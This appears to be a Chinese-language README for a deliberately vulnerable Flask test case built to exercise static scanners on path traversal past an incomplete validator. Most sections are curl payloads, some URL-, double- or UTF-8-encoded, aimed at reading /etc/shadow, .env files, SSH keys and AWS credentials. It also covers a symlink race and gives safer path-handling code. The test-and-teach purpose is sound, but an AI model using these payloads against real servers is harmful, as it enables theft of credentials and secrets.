# Path Traversal Test Case 02 - Validation Bypass (Partial Defense)

## 漏洞描述
本测试用例展示了不完整的路径验证如何被绕过。虽然应用实现了路径检查，但验证逻辑存在多个弱点。

## 架构
- **入口点**: `app.py` - Flask文档查看API
- **控制器**: `routes/document.py` - 文档读取控制器
- **服务层**: `services/document.py` - 文档文件操作 **(SINK点)**
- **模型层**: `models/access_tracker.py` - 访问追踪
- **工具类**: `utils/path_validator.py` - 不完整的验证器

## 数据流
```
HTTP Request (doc_name parameter)
    ↓
app.py:view_document() [SOURCE]
    ↓
DocumentController.get_document() [PROPAGATION]
    ↓
PathValidator.is_safe_path() [INCOMPLETE VALIDATION]
    ↓
DocumentService.read_document() [SINK - STILL VULNERABLE]
    ↓
open(bypassed_path) [FILE ACCESS]
```

## 防护机制及绕过方法

### 1. 字面量模式检查 (`utils/path_validator.py:11-32`)

**防护内容**:
```python
blocked_patterns = ['../', '..\\', '/../', '\\..\\']
```

**绕过方法**:
```bash
# URL编码
curl "http://localhost:5007/api/documents/view?doc_name=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"

# 双重编码
curl "http://localhost:5007/api/documents/view?doc_name=%252e%252e%252f%252e%252e%252fetc%252fpasswd"

# Unicode编码
curl "http://localhost:5007/api/documents/view?doc_name=..%c0%afetc%c0%afpasswd"

# 绝对路径
curl "http://localhost:5007/api/documents/view?doc_name=/etc/passwd"

# 混合编码 (Windows)
curl "http://localhost:5007/api/documents/view?doc_name=..%5c..%5cWindows%5cwin.ini"
```

### 2. 扩展名检查 (`utils/path_validator.py:34-40`)

**防护内容**:
- 检查文件扩展名是否在白名单中

**问题**:
- 只检查扩展名，不检查完整路径
- 穿越序列可以在扩展名之前

**绕过示例**:
```bash
# 扩展名正确,但路径包含穿越
curl "http://localhost:5007/api/documents/view?doc_name=../../../etc/passwd.txt"
curl "http://localhost:5007/api/media/image?path=../../config/secrets.png"
```

## 漏洞点详解

### 漏洞1: URL编码绕过字面量检查
**原理**: 验证器只检查字面量字符串`../`和`..\`，但不解码URL编码

**攻击示例**:
```bash
# 原始: ../../../etc/passwd
# 编码: %2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
curl "http://localhost:5007/api/documents/view?doc_name=%2e%2e%2f%2e%2e%2fetc%2fpasswd.txt"

# 部分编码
curl "http://localhost:5007/api/documents/view?doc_name=..%2f..%2fetc%2fpasswd.txt"

# 编码反斜杠 (Windows)
curl "http://localhost:5007/api/documents/view?doc_name=..%5c..%5cWindows%5cwin.ini.txt"
```

### 漏洞2: 绝对路径绕过
**原理**: 验证器不检查绝对路径，只检查相对路径穿越序列

**攻击示例**:
```bash
# Linux绝对路径
curl "http://localhost:5007/api/documents/view?doc_name=/etc/passwd.txt"
curl "http://localhost:5007/api/documents/view?doc_name=/etc/shadow.txt"

# Windows绝对路径
curl "http://localhost:5007/api/documents/view?doc_name=C:\Windows\win.ini.txt"
curl "http://localhost:5007/api/documents/view?doc_name=C:\Windows\System32\drivers\etc\hosts.txt"
```

### 漏洞3: 双重URL编码
**原理**: 应用可能在不同层解码，双重编码可以绕过第一层检查

**攻击示例**:
```bash
# %252e = %2e = .
curl "http://localhost:5007/api/documents/view?doc_name=%252e%252e%252f%252e%252e%252fetc%252fpasswd.txt"
```

### 漏洞4: Unicode/UTF-8编码
**原理**: 使用Unicode编码的路径分隔符绕过字面量检查

**攻击示例**:
```bash
# Unicode斜杠 (%c0%af)
curl "http://localhost:5007/api/documents/view?doc_name=..%c0%af..%c0%afetc%c0%afpasswd.txt"

# UTF-8过长编码
curl "http://localhost:5007/api/documents/view?doc_name=..%c1%9c..%c1%9cWindows%c1%9cwin.ini.txt"
```

### 漏洞5: 混合编码技术
**原理**: 结合多种编码方式增加检测难度

**攻击示例**:
```bash
# URL编码 + 大小写混合
curl "http://localhost:5007/api/documents/view?doc_name=%2E%2E%2f%2E%2E%2fetc%2fpasswd.txt"

# 部分编码 + 正常字符
curl "http://localhost:5007/api/documents/view?doc_name=..%2f..%2f..%2fetc/passwd.txt"
```

## TOCTOU (Time-of-Check-Time-of-Use) 问题

即使实现了路径检查:
```python
if is_within_base_directory(base, path):
    # Check passes
    # ... time gap ...
    open(path)  # File may have changed via symlink
```

攻击者可以:
1. 提供合法路径通过检查
2. 在检查和使用之间改变符号链接
3. 实际访问指向敏感文件

## 完整攻击场景

### 场景1: 配置文件读取
```bash
# URL编码绕过字面量检查
curl "http://localhost:5007/api/documents/view?doc_name=%2e%2e%2f%2e%2e%2f%2e%2e%2fconfig%2fdatabase.yml.txt"

# 绝对路径
curl "http://localhost:5007/api/documents/view?doc_name=/app/config/database.yml.txt"

# 读取环境变量
curl "http://localhost:5007/api/documents/view?doc_name=%2e%2e%2f%2e%2e%2f.env.txt"
```

### 场景2: 源码泄露
```bash
# 读取应用源码
curl "http://localhost:5007/api/documents/view?doc_name=%2e%2e%2f%2e%2e%2fapp.py.txt"

# 读取控制器
curl "http://localhost:5007/api/documents/view?doc_name=/app/routes/document.py.txt"

# 读取验证器代码（暴露更多漏洞）
curl "http://localhost:5007/api/documents/view?doc_name=%2e%2e%2futils%2fpath_validator.py.txt"
```

### 场景3: 凭证窃取
```bash
# 读取SSH密钥
curl "http://localhost:5007/api/documents/view?doc_name=/home/user/.ssh/id_rsa.txt"

# 读取AWS凭证
curl "http://localhost:5007/api/documents/view?doc_name=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fhome%2fuser%2f.aws%2fcredentials.txt"

# 读取密码文件
curl "http://localhost:5007/api/documents/view?doc_name=/etc/shadow.txt"
```

### 场景4: 系统信息收集
```bash
# Linux系统信息
curl "http://localhost:5007/api/documents/view?doc_name=/etc/passwd.txt"
curl "http://localhost:5007/api/documents/view?doc_name=/proc/version.txt"

# Windows系统信息
curl "http://localhost:5007/api/documents/view?doc_name=C:\Windows\win.ini.txt"
curl "http://localhost:5007/api/documents/view?doc_name=C:\Windows\System32\drivers\etc\hosts.txt"
```

## 正确的防护方法

### 1. 使用安全的路径处理
```python
from pathlib import Path

def safe_join(base, user_path):
    base_path = Path(base).resolve()
    full_path = (base_path / user_path).resolve()

    # Check if resolved path is within base
    if not str(full_path).startswith(str(base_path)):
        raise ValueError("Invalid path")

    return full_path
```

### 2. 白名单验证
```python
def validate_filename(filename):
    # Only allow alphanumeric, dash, underscore, dot
    if not re.match(r'^[a-zA-Z0-9._-]+$', filename):
        raise ValueError("Invalid filename")
```

### 3. 使用文件ID映射
```python
# 不直接使用用户输入的路径
file_map = {
    'doc1': 'documents/report.pdf',
    'doc2': 'documents/manual.pdf'
}
actual_path = file_map.get(user_id)
```

### 4. Chroot或容器隔离
- 使用chroot限制文件访问
- 容器化应用限制可访问路径

## 预期检测
静态扫描工具应该检测到:
- 路径验证使用黑名单而非白名单
- 验证不完整，存在多个参数未检查
- 路径规范化后没有验证结果
- 存在编码绕过的可能
- 未一致使用安全的路径检查函数
- TOCTOU漏洞风险
- 应该使用Path.resolve()并检查结果
- 多个参数中只验证了部分
